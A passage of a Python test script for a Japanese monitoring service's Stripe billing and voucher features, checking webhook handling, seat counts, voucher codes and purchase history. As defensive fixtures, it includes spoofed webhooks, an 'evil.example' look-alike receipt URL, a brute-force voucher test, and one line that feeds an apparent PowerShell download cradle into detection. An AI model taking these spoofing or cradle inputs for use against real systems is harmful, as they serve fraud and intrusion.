          "a message with a wrong signature, an old one, one with none, one that is not a message, one too large: refused, and nothing changes")
    r = hook("checkout.session.completed", session)
    b = bill()
    check(r.status_code == 200 and r.json() == {"ok": True} and b.state == "active" and b.seats == 2 and b.customer == "cus_T1"
          and b.sub == "sub_1" and b.period_end is not None and checkouts(session_id="cs_test_1")[0].state == "done" and may_use_ai(),
          "the signed message that the plan is paid puts the organization on the plan, and the AI is offered")
    check("invite" not in AI.get("/").text and "標準プランなら" not in AI.get(f"/alerts/{newest_ai_alert()}").text,
          "an organization on the plan is not told what the plan would do")
    db_set(Tenant, [Tenant.id == ai_tid], ai_on=0)
    check("「AI による分析」は、まだ使っていません" in plan_page() and "AI による分析の設定を開く" in plan_page()
          and "AI による分析の設定を開く" not in plan_page(PV), "paid, but the AI not switched on: the page says so and shows the way")
    db_set(Tenant, [Tenant.id == ai_tid], ai_on=1)
    n_before = len(stripe_log)
    billing._prices.clear()
    AI.get("/settings?s=notify"), AI.get("/settings?s=ai")
    check(len(stripe_log) == n_before and "まだ使っていません" not in plan_page(), "Stripe is asked for the amounts only by the page that shows them")
    page = plan_page()
    check("標準プランを利用しています (2 台分)" in page and "利用中" in page and "次の更新日" in page and "2027 年 1 月" in page
          and "標準プランを申し込む" not in page and "支払い方法・領収書・解約" in page and "今月は" in page,
          "the page shows the plan: how many PCs, until when, and the way to the card and the receipts")
    check(hook("checkout.session.completed", session).status_code == 200 and bill().seats == 2
          and pay_post(AI, "/settings/plan/start").headers["location"] == PLAN and len(checkouts(kind="plan", state="pending")) == 0,
          "the same message a second time changes nothing, and the plan cannot be bought twice")
    aipage = AI.get("/settings?s=ai").text
    check("AI による分析</b>" in aipage and "契約しているパソコン 1 台につき 10 回" in visible(aipage) and month_readings() == 30,
          "the paying organization finds 「AI による分析」 in its settings, with the month's readings counted from the PCs paid for")

    # --- the Stripe account sells other things too: what is not ours is left alone, and Stripe is not asked about it
    n_before = len(stripe_log)
    check(hook("checkout.session.completed", {"id": "cs_other", "status": "complete", "payment_status": "paid", "mode": "payment",
                                               "client_reference_id": "donation-2026-12", "customer": "cus_other"}).status_code == 200
          and hook("customer.subscription.updated", {"id": "sub_other", "customer": "cus_other", "status": "active"}).status_code == 200
          and hook("invoice.paid", {"id": "in_1", "customer": "cus_T1"}).status_code == 200
          and len(stripe_log) == n_before and bill().seats == 2 and points_now() == 0,
          "a payment and a subscription for something else on the same Stripe account are answered and left alone")

    # --- more PCs than are paid for: said on the page, changed only when the owner says so
    TestClient(app).post("/api/v1/enroll", json={"token": make_token(AI), "hostname": "HITSUJI-PC03", "user": "高橋"})
    page = plan_page()
    check("登録しているパソコンは 3 台で、契約は 2 台分です" in page and "契約を 3 台にする" in page and bill().seats == 2
          and month_readings() == 30 and "契約を 3 台にする" not in plan_page(PV),
          "a PC added later is not paid for by itself: the page says so and offers the owner the change")
    n_before = len(stripe_posts())
    check(pay_post(AI, "/settings/plan/seats", n="5").headers["location"] == PLAN
          and pay_post(PM, "/settings/plan/seats", n="3").headers["location"] == PLAN
          and len(stripe_posts()) == n_before and bill().seats == 2,
          "the change is made only for the number the page showed, and only by the owner")
    r = pay_post(AI, "/settings/plan/seats", n="3")
    last = stripe_posts()[-1]
    check(r.headers["location"] == PLAN and last[1] == "subscription_items/si_1"
          and last[2] == {"quantity": 3, "proration_behavior": "create_prorations"} and bill().seats == 3
          and "契約の台数を 3 台にしました" in plan_page() and "3 台 (合計で月 900 円 (税込))" in plan_page(),
          "the owner's change goes to Stripe as the new number of PCs, and what Stripe then says is what is kept")
    settings.ai_per_pc = 20
    check(month_readings() == 60, "the month's readings follow the PCs paid for")
    settings.ai_per_pc = 10

    # --- readings bought on top: given once, when the money is there
    r = pay_post(AI, "/settings/plan/points", packs="2")
    f = stripe_posts()[-1][2]
    co = checkouts(kind="points")[-1]
    check(r.headers["location"].startswith("https://checkout.stripe.com/") and f["mode"] == "payment"
          and f["line_items[0][price]"] == "price_pts" and f["line_items[0][quantity]"] == 2 and f["customer"] == "cus_T1"
          and co.gives == 200 and points_now() == 0 and "1 口は 100 回で、500 円 (税込)です" in plan_page(),
          "readings are bought by the pack on Stripe's page, by the customer Stripe already knows")
    session = paid_at_stripe(co.session_id, status="unpaid")      # e.g. a bank transfer that has not arrived
    check(hook("checkout.session.completed", session).status_code == 200 and points_now() == 0 and checkouts(kind="points")[-1].state == "pending",
          "a pack whose money is not there yet gives nothing")
    session = paid_at_stripe(co.session_id)
    check(hook("checkout.session.async_payment_succeeded", session).status_code == 200 and points_now() == 200,
          "when the money arrives the readings are given")
    check(hook("checkout.session.async_payment_succeeded", session).status_code == 200
          and hook("checkout.session.completed", session).status_code == 200 and points_now() == 200
          and "追加の回数が 200 回残っています" in plan_page(back=True) and points_now() == 200,
          "the same payment told again, by any way, gives nothing more")
    # a payment link of the same Stripe account takes the word from whoever opens it: the word alone buys nothing
    r = pay_post(AI, "/settings/plan/points", packs="1")
    co = checkouts(kind="points")[-1]
    cheap = {"id": "cs_link_1", "status": "complete", "payment_status": "paid", "mode": "payment",
             "client_reference_id": co.token, "customer": "cus_T1"}
    check(hook("checkout.session.completed", cheap).status_code == 200 and points_now() == 200
          and checkouts(kind="points")[-1].state == "pending",
          "a payment made elsewhere that carries our word is not the page made here: it gives nothing")
    hook("checkout.session.completed", paid_at_stripe(co.session_id))
    check(points_now() == 300, "...and the page made here still gives what it was for")
    db_set(Tenant, [Tenant.id == ai_tid], ai_points=200)
    check(pay_post(AI, "/settings/plan/points", packs="999").status_code == 303 and stripe_posts()[-1][2]["line_items[0][quantity]"] == billing.MAX_PACKS
          and pay_post(PM, "/settings/plan/points", packs="1").headers["location"] == PLAN + "&t=points",
          "the number of packs has a limit, and an admin cannot buy")

    # --- the message is late: coming back from Stripe's page asks Stripe
    r = pay_post(AI, "/settings/plan/points", packs="1")
    co = checkouts(kind="points")[-1]
    paid_at_stripe(co.session_id)
    check(points_now() == 200 and "追加の回数が 300 回残っています" in plan_page(back=True) and points_now() == 300
          and "追加の回数が 300 回残っています" in plan_page(back=True) and points_now() == 300
          and hook("checkout.session.completed", stripe["sessions"][co.session_id]).status_code == 200 and points_now() == 300,
          "what was paid is given when the person comes back, without waiting for the message; the late message then gives nothing more")
    left_open = checkouts(kind="points", state="pending")[-1].session_id      # the ten packs nobody paid for
    stripe["sessions"][left_open]["status"] = "expired"
    check(hook("checkout.session.expired", stripe["sessions"][left_open]).status_code == 200
          and checkouts(session_id=left_open)[0].state == "expired" and points_now() == 300,
          "a page that ran out unpaid is closed here too")

    # --- the card, the receipts, ending: Stripe's own page
    r = pay_post(AI, "/settings/plan/portal")
    last = stripe_posts()[-1]
    check(r.headers["location"] == "https://billing.stripe.com/p/session/test_1" and last[1] == "billing_portal/sessions"
          and set(last[2]) == {"customer", "locale", "return_url"} and last[2]["customer"] == "cus_T1" and last[2]["locale"] == "ja"
          and pay_post(PV, "/settings/plan/portal").headers["location"] == PLAN,
          "the owner is sent to Stripe's page for the card and the receipts; nobody else is")
    AI.cookies.set("sheepdog_lang", "ko")
    pay_post(AI, "/settings/plan/portal")
    in_ko = stripe_posts()[-1][2].get("locale")
    AI.cookies.delete("sheepdog_lang")
    check(in_ko == "ko", "Stripe's page opens in the language the person reads the pages in")

    # --- what Stripe says about the subscription is asked for, never read off a message
    sub = stripe["subs"]["sub_1"]
    sub["items"]["data"][0]["quantity"], sub["cancel_at_period_end"] = 7, True
    check(hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1", "status": "canceled",
                                                 "items": {"data": [{"quantity": 99, "price": {"id": "price_pc"}}]}}).status_code == 200
          and bill().seats == 7 and bill().state == "active" and bill().ending == 1,
          "a message about the subscription only makes this server ask Stripe: what the message itself says is not believed")
    page = plan_page()
    check("終わる日" in page and "この日まで使えます" in page and "契約を 3 台にする" not in page,
          "a plan that was ended at Stripe is shown as ending, with the day")
    sub["status"], sub["cancel_at_period_end"] = "past_due", False
    stripe["fail"] = "busy"
    check(hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"}).status_code == 503 and bill().state == "active",
          "when Stripe cannot be asked, the message is answered with an error so that Stripe sends it again")
    stripe["fail"] = None
    check(hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"}).status_code == 200 and bill().state == "past_due"
          and may_use_ai() and "前回の支払いを確認できていません" in plan_page(),
          "a payment that failed once does not stop the plan at once: the page tells the owner to look at the card")
    sub["status"], sub["pause_collection"] = "active", {"behavior": "void", "resumes_at": None}
    hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"})
    paused = (bill().state, may_use_ai(), "一時停止中" in plan_page())
    sub["pause_collection"] = None
    hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"})
    check(paused == ("paused", False, True) and bill().state == "active" and may_use_ai(),
          "a subscription whose payments were paused at Stripe is not counted as paid, and is again when they go on")
    sub["items"]["data"].append({"id": "si_x", "quantity": 50, "price": {"id": "price_something_else"}})
    sub["status"] = "active"
    # --- two messages about one subscription in the same moment (ending a plan sends two): the
    #     database refuses the second writer; the message is handled once more and Stripe gets 200
    from sqlalchemy.exc import OperationalError as _Clash
    real_on_event, clashes = billing.on_event, []
    def clash_once(db, event):
        if not clashes:
            clashes.append(1)
            raise _Clash("UPDATE billing", {}, Exception("(1020, 'Record has changed since last read in table billing')"))
        return real_on_event(db, event)
    billing.on_event = clash_once
    try:
        r = hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"})
        check(r.status_code == 200 and clashes == [1], "a message that met another writer of the same row is handled once more, and answered 200")
        def clash_always(db, event):
            raise _Clash("UPDATE billing", {}, Exception("(1020, ...)"))
        billing.on_event = clash_always
        check(hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"}).status_code == 500,
              "...and if it meets one again, Stripe is told so (it sends the message again later)")
    finally:
        billing.on_event = real_on_event
    hook("customer.subscription.updated", {"id": "sub_1", "customer": "cus_T1"})
    check(bill().seats == 7, "only the line of the plan's own price counts as PCs paid for")

    stripe["subs"]["sub_gift"] = {"id": "sub_gift", "customer": "cus_T1", "status": "active", "cancel_at_period_end": False,
                                  "items": {"data": [{"id": "si_gift", "quantity": 1, "price": {"id": "price_monthly_gift"}}]}}
    check(hook("customer.subscription.created", {"id": "sub_gift", "customer": "cus_T1"}).status_code == 200
          and bill().sub == "sub_1" and bill().seats == 7 and may_use_ai(),
          "the same customer subscribing to something else the account sells does not touch the plan")

    # --- the plan ends: the AI is no longer offered, what was bought stays
    sub["status"] = "canceled"
    check(hook("customer.subscription.deleted", {"id": "sub_1", "customer": "cus_T1"}).status_code == 200
          and bill().state == "canceled" and not may_use_ai() and points_now() == 300,
          "when the plan has ended the AI is no longer offered; readings that were bought are kept")
    check('class="card invite"' in AI.get("/").text, "...and the first page says again what the plan adds")
    page = plan_page()
    sent[:] = []
    ingest(key_ai, packed(inner="Get-Date; " + CRADLE, rule="ps_encoded_hidden_after_plan"))
    check("標準プランは使っていません (終了しました)" in page and "標準プランを申し込む" in page and "これまでの領収書を見る" in page
          and "AI による分析</b>" not in AI.get("/settings").text and not sent,
          "the page says the plan has ended and offers it again; nothing is sent to the AI any more")

    # --- on the plan again: the customer Stripe knows is used, and a late message about the old plan changes nothing
    r = pay_post(AI, "/settings/plan/start")
    f = stripe_posts()[-1][2]
    co = checkouts(kind="plan")[-1]
    hook("checkout.session.completed", paid_at_stripe(co.session_id, sub_id="sub_again"))
    check(f["customer"] == "cus_T1" and f["line_items[0][quantity]"] == 3 and bill().sub == "sub_again" and bill().state == "active"
          and bill().seats == 3 and may_use_ai(), "the plan can be taken again, by the same customer at Stripe")
    check(hook("customer.subscription.deleted", {"id": "sub_1", "customer": "cus_T1"}).status_code == 200
          and bill().sub == "sub_again" and bill().state == "active" and may_use_ai(),
          "a late message about the plan that ended does not end the new one")

    # --- a payment by another customer than the one kept here does not move the plan
    stripe["subs"]["sub_evil"] = {"id": "sub_evil", "customer": "cus_evil", "status": "active", "cancel_at_period_end": False,
                                  "items": {"data": [{"id": "si_evil", "quantity": 900, "price": {"id": "price_pc"}}]}}
    check(hook("customer.subscription.updated", {"id": "sub_evil", "customer": "cus_T1"}).status_code == 200
          and bill().sub == "sub_again" and bill().seats == 3, "a subscription of another customer is not taken for this organization's")

    # --- an amount that cannot be said in yen is not guessed at
    stripe["prices"]["price_pc"] = {**stripe["prices"]["price_pc"], "currency": "usd"}
    billing._prices.clear()
    check("金額は、支払いのページに表示されます" in plan_page() and "円 (税込))" not in plan_page() and "合計で" not in plan_page(), "a price not in yen is left for Stripe's page to show")
    stripe["prices"]["price_pc"]["currency"] = "jpy"
    billing._prices.clear()

    # --- one organization's plan is its own
    check("無料で使っています" in visible(A.get(PLAN).text) and "標準プランを利用しています" not in A.get(PLAN).text
          and bill(a_tid) is None, "another organization sees its own plan: none")
    check(not any("sk_" in str(c) or "rk_test_smoke" in str(c) for c in stripe_log),
          "the key is not among what is handed around (it goes in a header of the one place that talks to Stripe)")
finally:
    billing.call = real_stripe
    billing._prices.clear()
    (settings.stripe_key, settings.stripe_webhook_secret, settings.stripe_price_pc, settings.stripe_price_points,
     settings.points_per_pack, settings.ai_tenants, settings.ai_per_pc, settings.ai_min) = keep_pay

# ------------------------------------------------------------------ a voucher instead of a card (app/voucher.py)
import contextlib  # noqa: E402
from app import voucher  # noqa: E402
from app.models import Voucher  # noqa: E402

TICKET = "/settings/plan/ticket"


def b_on():
    with SessionLocal() as s:
        return ai.offered(s, b_tid), ai.included(s, b_tid), s.get(Tenant, b_tid).ai_points


def made(**kw):
    with SessionLocal() as s:
        v, code = voucher.issue(s, **kw)
        return v.id, code


def ticket(vid):
    with SessionLocal() as s:
        return s.get(Voucher, vid)


def typed(client, code, clear=True):
    """Type a code on the page; what the page says next."""
    if clear:
        ratelimit._buckets.clear()
    r = post(client, TICKET, PLAN, code=code)
    return r.status_code, visible(client.get(r.headers["location"]).text) if r.status_code == 303 else ""


keep_pay = (settings.stripe_key, settings.stripe_webhook_secret, settings.stripe_price_pc, settings.stripe_price_points,
            settings.ai_tenants, settings.ai_per_pc, settings.ai_min)
real_stripe, billing.call = billing.call, fake_stripe
try:
    settings.stripe_key = settings.stripe_webhook_secret = settings.stripe_price_pc = settings.stripe_price_points = ""
    settings.ai_tenants, settings.ai_per_pc, settings.ai_min = "", 10, 30
    n_stripe = len(stripe_log)
    with SessionLocal() as s:
        check(not voucher.offered(s) and billing.view(s, s.get(Tenant, b_tid), utcnow()) is None,
              "where no 利用券 was ever made and the plan is not sold, there is no 料金プラン at all")
    check(post(B, TICKET, "/settings", code="ABCD-EFGH-JKMN-PQRS").status_code == 303 and b_on()[0] is False,
          "...and typing something at the address of the code gives nothing")

    # --- the operator makes a code: it is not kept as it is, and no two are alike
    v1, code1 = made(seats=5, months=12, points=200, note="for AcmeB")
    codes = {made(seats=1, months=1)[1] for _ in range(40)}
    with SessionLocal() as s:
        rows = s.query(Voucher).all()
        dump = " ".join(f"{r.code_hash} {r.tail} {r.note}" for r in rows)
    check(len(code1) == 16 and all(ch in voucher.ALPHABET for ch in code1) and len(codes) == 40 and code1 not in codes
          and len({r.code_hash for r in rows}) == 41 and code1 not in dump and voucher.show(code1) not in dump
          and ticket(v1).code_hash == hashlib.sha256(code1.encode()).hexdigest() and ticket(v1).tail == code1[-4:],
          "a code is 16 symbols drawn at random, every one its own; the table keeps its SHA-256 and its last 4 symbols, not the code")
    try:
        with SessionLocal() as s:
            s.add(Voucher(code_hash=ticket(v1).code_hash, seats=99, months=36))
            s.commit()
        twice = True
    except Exception:
        twice = False
    check(not twice, "the database itself refuses a second row with the same code")
    for bad in ({"seats": 0, "months": 1}, {"seats": 1, "months": 0}, {"seats": 1, "months": 37}, {"seats": 2001, "months": 1},
                {"seats": 1, "months": 1, "points": -1}, {"seats": 1, "months": 1, "days": 0}):
        try:
            made(**bad)
            check(False, f"a code for {bad} is not made")
        except ValueError:
            pass

    # --- the page: a part of the settings now, with a box for the code and nothing about a card
    page = plan_page(B)
    check("利用券 (支払いコード) を使う" in page and "このコードを使う" in page and "無料で使っています" in page
          and "標準プランを申し込む" not in page and "Stripe" not in page and "for AcmeB" not in page and code1[-4:] not in page
          and not any(w in page for w in JARGON),
          "where only 利用券 are handed out, the page has the box for a code and says nothing of a card or of Stripe")
    check("料金プラン" in B.get("/settings").text, "...and the list of the settings has 料金プラン")

    # --- what is not a code, and who may type one
    code_n, said = typed(B, "hello")
    check(code_n == 303 and "コードの形が違います" in said and not b_on()[0], "something not written like a code: said so, nothing given")
    wrong = code1[:-1] + ("A" if code1[-1] != "A" else "B")
    check("このコードは使えません" in typed(B, wrong)[1] and not b_on()[0] and ticket(v1).tenant_id is None,
          "a code nobody made: refused, in the words used for a code that was used")
    ratelimit._buckets.clear()
    check(B.post(TICKET, data={"code": code1, "csrf": "x"}, follow_redirects=False).status_code == 303 and ticket(v1).tenant_id is None,
          "a code sent without the page's own word (CSRF) is not taken")
    db_set(User, [User.tenant_id == b_tid], role="admin")
    check("代表の管理者だけ" in typed(B, code1)[1] and ticket(v1).tenant_id is None and 'name="code"' not in plan_page(B),
          "only the owner types a code: an admin has no box, and the address refuses")
    db_set(User, [User.tenant_id == b_tid], role="owner")

    # --- guessing is slowed down, whatever is typed
    ratelimit._buckets.clear()
    tries = [typed(B, wrong, clear=False)[1] for _ in range(6)]
    check(all("このコードは使えません" in t for t in tries[:5]) and "入力が続いています" in tries[5]
          and "入力が続いています" in typed(B, code1, clear=False)[1] and ticket(v1).tenant_id is None,
          "after 5 codes in 10 minutes an organization waits: even the right code is not taken then")

    # --- the code is typed (as a person types it): on the plan, for the PCs and months it says
    before = utcnow().replace(microsecond=0)     # (MariaDB keeps whole seconds)
    code_n, said = typed(B, "  " + voucher.show(code1).lower().replace("-", " ‐ ") + " ")
    v = ticket(v1)
    y = voucher.add_months(v.starts_at, 12)
    check("利用券を使いました" in said and "5 台分" in said and "AI の回数も 200 回加わりました" in said
          and v.tenant_id == b_tid and v.used_by is not None and before - dt.timedelta(seconds=2) <= v.starts_at <= utcnow()
          and v.ends_at == y and b_on() == (True, 50, 200),
          "the code typed in small letters with spaces: the organization is on the plan for 5 PCs and 12 months, with the readings")
    page = plan_page(B)
    check("標準プランを利用しています (利用券 · 5 台分)" in page and "利用券で利用中" in page and "使える期限" in page
          and "カードの支払いはありません" in page and "請求はありません" in page and "標準プランを申し込む" not in page
          and "契約を" not in page and "支払い方法・領収書・解約" not in page,
          "the page says the plan runs on a 利用券, until when, and that nothing will be charged; no button leads to Stripe")
    check("AI による分析" in B.get("/settings").text and len(stripe_log) == n_stripe,
          "「AI による分析」 is now a part of the settings; Stripe was asked nothing in all this")

    # --- one code, once
    check("このコードは使えません" in typed(B, code1)[1] and ticket(v1).ends_at == y and b_on()[2] == 200,
          "the same code typed again gives nothing more")
    with SessionLocal() as s:
        try:
            voucher.use(s, s.get(Tenant, a_tid), None, code1, utcnow())
            other = True
        except voucher.Refused as exc:
            other = exc.why
    check(other == "no" and "無料で使っています" in plan_page(A) and "標準プランを利用しています" not in plan_page(A)
          and ticket(v1).tenant_id == b_tid, "another organization cannot use a code that was used; it is not on the plan")

    # --- a second code follows the first: no day is lost by typing it early
    v2, code2 = made(seats=3, months=1)
    said = typed(B, code2)[1]
    w = ticket(v2)
    check(w.starts_at == y and w.ends_at == voucher.add_months(y, 1) and "から始まります" in said and b_on()[:2] == (True, 50)
          and "利用券 2 枚分" in plan_page(B), "a second code begins on the day the first ends")

    # --- a code taken back, a code past its day
    v3, code3 = made(seats=1, months=1)
    with SessionLocal() as s:
        took, again, used = voucher.revoke(s, v3), voucher.revoke(s, v3), voucher.revoke(s, v1)
    v4, code4 = made(seats=1, months=1, days=30, now=utcnow() - dt.timedelta(days=31))
    v5, code5 = made(seats=1, months=1, days=None)
    check(took and not again and not used and "このコードは使えません" in typed(B, code3)[1] and "このコードは使えません" in typed(B, code4)[1]
          and ticket(v3).tenant_id is None and ticket(v4).tenant_id is None and ticket(v5).expires_at is None,
          "a code the operator took back and a code past its last day are refused; a used code cannot be taken back")
    with SessionLocal() as s:
        now_ = utcnow()
        check([voucher.state(ticket(i), now_) for i in (v1, v3, v4, v5)] == ["used", "revoked", "expired", "unused"],
              "the operator's list tells used, taken back, past its day and unused apart")

    # --- the months are over: off the plan by itself, what was given on top stays
    db_set(Voucher, [Voucher.tenant_id == b_tid], starts_at=utcnow() - dt.timedelta(days=400), ends_at=utcnow() - dt.timedelta(days=1))
    page = plan_page(B)
    check(b_on() == (False, 30, 200) and "無料で使っています" in page and 'name="code"' in page
          and "AI による分析</b>" not in B.get("/settings").text,
          "when the months are over the organization is off the plan without anything being done; the readings it was given stay")
    check("利用券を使いました" in typed(B, code5)[1] and b_on()[:2] == (True, 30) and ticket(v5).starts_at >= before,
          "a new code puts it on the plan again, from today")

    # --- the months of a code: the same day of a later month, the last day where the month is short
    D = dt.datetime
    check(voucher.add_months(D(2026, 12, 28, 4, 0), 1) == D(2027, 1, 28, 4, 0) and voucher.add_months(D(2027, 1, 31), 1) == D(2027, 2, 28)
          and voucher.add_months(D(2027, 11, 30), 3) == D(2028, 2, 29) and voucher.add_months(D(2026, 6, 15), 36) == D(2029, 6, 15),
          "months are counted by the calendar")
    check(voucher.normalize("abcd-efgh-jkmn-pqrs") == "ABCDEFGHJKMNPQRS" and voucher.normalize("ＡＢＣＤ－ＥＦＧＨ－ＪＫＭＮ－ＰＱＲＳ") == "ABCDEFGHJKMNPQRS"
          and voucher.normalize("ABCD-EFGH-JKMN-PQR") is None and voucher.normalize("ABCD-EFGH-JKMN-PQR0") is None and voucher.normalize("") is None,
          "a code typed in small or full-width letters is the same code; one that is short, or has a symbol no code has, is none")

    # --- beside a card: not while the card is charged every month; after the plan by card was ended, from its last day
    settings.stripe_key, settings.stripe_webhook_secret, settings.stripe_price_pc = "rk_test_smoke", "whsec_test", "price_pc"
    billing._prices.clear()
    v6, code6 = made(seats=9, months=2)
    card_end = (utcnow() + dt.timedelta(days=20)).replace(microsecond=0)
    db_set(Billing, [Billing.tenant_id == ai_tid], state="active", seats=3, ending=0, period_end=card_end)
    page = plan_page()
    code_n, said = typed(AI, code6)
    check("いまはカードで支払っています" in said and ticket(v6).tenant_id is None and 'name="code"' not in page
          and "先に「いまのプラン」のタブの「支払い方法・領収書・解約」から解約" in page,
          "while a card is charged every month a code is not taken, and the page says what to do first")
    db_set(Billing, [Billing.tenant_id == ai_tid], ending=1)
    said = typed(AI, code6)[1]
    page = plan_page()
    check("利用券を使いました" in said and ticket(v6).starts_at == card_end and ticket(v6).ends_at == voucher.add_months(card_end, 2)
          and "標準プランを利用しています (3 台分)" in page and "そのあと" in page and "利用券 (9 台分)" in page and month_readings() == 30,
          "once the plan by card was ended, the code begins on the day the card's last month runs to; until then the card's plan counts")
    db_set(Billing, [Billing.tenant_id == ai_tid], state="canceled")
    db_set(Voucher, [Voucher.id == v6], starts_at=utcnow() - dt.timedelta(days=1))
    page = plan_page()
    check(may_use_ai() and month_readings() == 90 and "標準プランを利用しています (利用券 · 9 台分)" in page
          and "標準プランを申し込む" not in page and "これまでの領収書" not in page
          and pay_post(AI, "/settings/plan/start").headers["location"] == PLAN and "すでに標準プラン" in plan_page(),
          "after the card's plan has ended the code carries the plan on; a card is not asked for while it does")

    # --- the tabs of the page, and Purchase history: what was bought, from what is kept here
    settings.stripe_price_points = "price_pts"       # readings are sold again (put back with the rest below)
    first, hist_html = AI.get(PLAN).text, AI.get(PLAN + "&t=hist").text
    tabs = re.findall(r'<a href="/settings\?s=plan(?:&amp;t=(\w+))?"( class="on")?', first[first.index('<nav class="tabs"'):first.index("</nav>", first.index('<nav class="tabs"'))])
    check(tabs == [("", ' class="on"'), ("points", ""), ("ticket", ""), ("hist", "")]
          and 'id="plan"' in first and not any(f'id="{k}"' in first for k in ("points", "ticket", "hist"))
          and 'id="hist"' in hist_html and 'id="plan"' not in hist_html
          and 'id="ticket"' in AI.get(PLAN + "&t=ticket").text and 'id="points"' in AI.get(PLAN + "&t=points").text
          and 'id="plan"' in AI.get(PLAN + "&t=nosuch").text,
          "the plan's page has tabs: one part is shown at a time, and a tab that does not exist is the first one")
    free = A.get(PLAN + "&t=points").text
    check('id="plan"' in free and 'id="points"' not in free and "t=points" not in free
          and "まだ購入はありません。" in visible(A.get(PLAN + "&t=hist").text),
          "who is not on the plan has no tab for buying readings, and an empty list says so")
    r = pay_post(AI, "/settings/plan/points", packs="3")
    co = checkouts(kind="points")[-1]
    hook("checkout.session.completed", {**paid_at_stripe(co.session_id), "amount_total": 1500, "currency": "JPY"})
    co = checkouts(kind="points")[-1]
    db_set(Checkout, [Checkout.id == checkouts(kind="plan", state="done")[0].id], amount=900, currency="jpy")
    hist = plan_page(t="hist")
    rows = re.findall(r"<tr><td>(.*?)</td><td>(.*?)</td><td class=\"num\">(.*?)</td><td>(.*?)</td></tr>", hist)
    check((co.state, co.amount, co.currency) == ("done", 1500, "jpy")
          and rows[0][1:] == ("AI による分析 追加 300 回", "1,500 円", "カード") and rows[0][0] == billing._day(co.done_at)
          and any(r[1].startswith("標準プランの申し込み (") and r[2:] == ("900 円", "カード") for r in rows)
          and any(r[1].startswith("AI による分析 追加") and r[2] == "—" for r in rows)
          and any(r[1].startswith("標準プラン (9 台、") and "<small>" in r[1] and r[2:] == ("請求なし", "利用券") for r in rows)
          and len(rows) == len(checkouts(state="done")) + sum(1 for v in SessionLocal().query(Voucher).filter(Voucher.tenant_id == ai_tid))
          and not any(c.state != "done" and billing._day(c.created_at) + "</td><td>x" in hist for c in checkouts()),
          "購入履歴 lists what was paid on Stripe's page (with the amount Stripe said, once it is kept) and the 利用券 used, newest first")
    check("AI による分析 追加 300 回" in plan_page(PV, t="hist")
          and "追加 300 回" not in plan_page(B, t="hist") and "追加 300 回" not in plan_page(A, t="hist"),
          "the list is the organization's own")

    # --- ...and what Stripe charged for the plan month by month: asked when the page is opened, not kept
    b_ai = SessionLocal().query(Billing).filter(Billing.tenant_id == ai_tid).first()
    t0 = int(checkouts(kind="plan", state="done")[0].done_at.replace(tzinfo=dt.timezone.utc).timestamp())
    day = 86400

    def invoice(n, reason, at, amount, customer=None, lines=((3, False),), url=None):
        return {"id": f"in_{n}", "object": "invoice", "customer": customer or b_ai.customer, "status": "paid", "billing_reason": reason,
                "amount_paid": amount, "currency": "jpy", "created": at - 60, "status_transitions": {"paid_at": at},
                "customer_email": "payer@example.test", "customer_name": "PAYER-NAME",
                "hosted_invoice_url": url or f"https://invoice.stripe.com/i/acct_1/test_{n}",
                "lines": {"data": [{"quantity": q, "proration": pro, "period": {"start": at, "end": at + 30 * day}} for q, pro in lines]}}
    stripe["invoices"] = [
        invoice(3, "subscription_cycle", t0 + 62 * day, 1500, lines=((2, True), (5, False))),
        invoice(9, "subscription_cycle", t0 + 50 * day, 77777, customer="cus_someone_else"),
        invoice(8, "manual", t0 + 45 * day, 55555),
        invoice(7, "subscription_update", t0 + 40 * day, 300, url="https://invoice.stripe.com.evil.example/i/x"),
        invoice(2, "subscription_cycle", t0 + 31 * day, 900),
        invoice(1, "subscription_create", t0 + 5, 900),
        {**invoice(6, "subscription_cycle", t0 + 20 * day, 44444), "amount_paid": "44444"}, "junk", None]
    asked = len(stripe_log)
    hist, kept = plan_page(t="hist"), len(checkouts(state="done")) + SessionLocal().query(Voucher).filter(Voucher.tenant_id == ai_tid).count()
    rows = re.findall(r'<tr><td>(.*?)</td><td>(.*?)</td><td class="num">(.*?)</td><td>(.*?)</td><td>(.*?)</td></tr>', hist)
    link = '<a href="https://invoice.stripe.com/i/acct_1/test_{}" target="_blank" rel="noopener noreferrer">領収書</a>'
    check(stripe_log[asked:] == [("GET", "invoices", {"customer": b_ai.customer, "status": "paid", "limit": 36}, "")]
          and [(r[1].split("<small>")[0], r[2], r[4]) for r in rows[:3]] == [
              ("標準プランの月額 (5 台)", "1,500 円", link.format(3)), ("標準プラン、月の途中の変更の精算", "300 円", ""),
              ("標準プランの月額 (3 台)", "900 円", link.format(2))]
          and all("〜" in r[1] and r[3] == "カード" for r in rows[:3]) and rows[0][0] == billing._day(dt.datetime.fromtimestamp(t0 + 62 * day, dt.timezone.utc).replace(tzinfo=None)),
          "the monthly charges are in the list as Stripe has them: the PCs of the plan's own line, the period, and Stripe's page of the receipt")
    check(len(rows) == kept + 4 - 1 and sum(1 for r in rows if r[4] == link.format(1)) == 1
          and sum(1 for r in rows if r[1].startswith("標準プランの申し込み (")) == len(checkouts(kind="plan", state="done")),
          "the first charge and the signing up kept here are one payment: one row, Stripe's")
    check(not any(w in hist for w in ("77,777", "55,555", "44,444", "evil.example", "PAYER-NAME", "payer@example.test")),
          "another customer's invoice, one that is not the plan's, a broken one and an address that is not Stripe's are left out")
    pv = plan_page(PV, t="hist")
    check("標準プランの月額 (5 台)" in pv and "invoice.stripe.com" not in pv and "領収書" not in pv,
          "who is not the owner sees the charges without the way to the receipts (they show the payer)")
    asked = len(stripe_log)
    plan_page(), plan_page(t="ticket")
    check(not any(c[1] == "invoices" for c in stripe_log[asked:]), "Stripe is asked for them on that tab only")
    stripe["fail"] = "busy"
    late = plan_page(t="hist")
    check("いま決済サービス (Stripe) につながらないため、標準プランの毎月の請求を表示できません。" in late and "毎月の請求と領収書を見る" in late
          and "標準プランの月額" not in late and "AI による分析 追加 300 回" in late and "標準プランの申し込み (" in late
          and "毎月の請求と領収書を見る" not in plan_page(PV, t="hist") and "つながらないため" not in hist,
          "when Stripe cannot be asked the list has what is kept here and says what is missing; the way to Stripe's page is the owner's")
    stripe["fail"], stripe["invoices"] = None, []
    hook("checkout.session.completed", {**paid_at_stripe(co.session_id), "amount_total": 1})
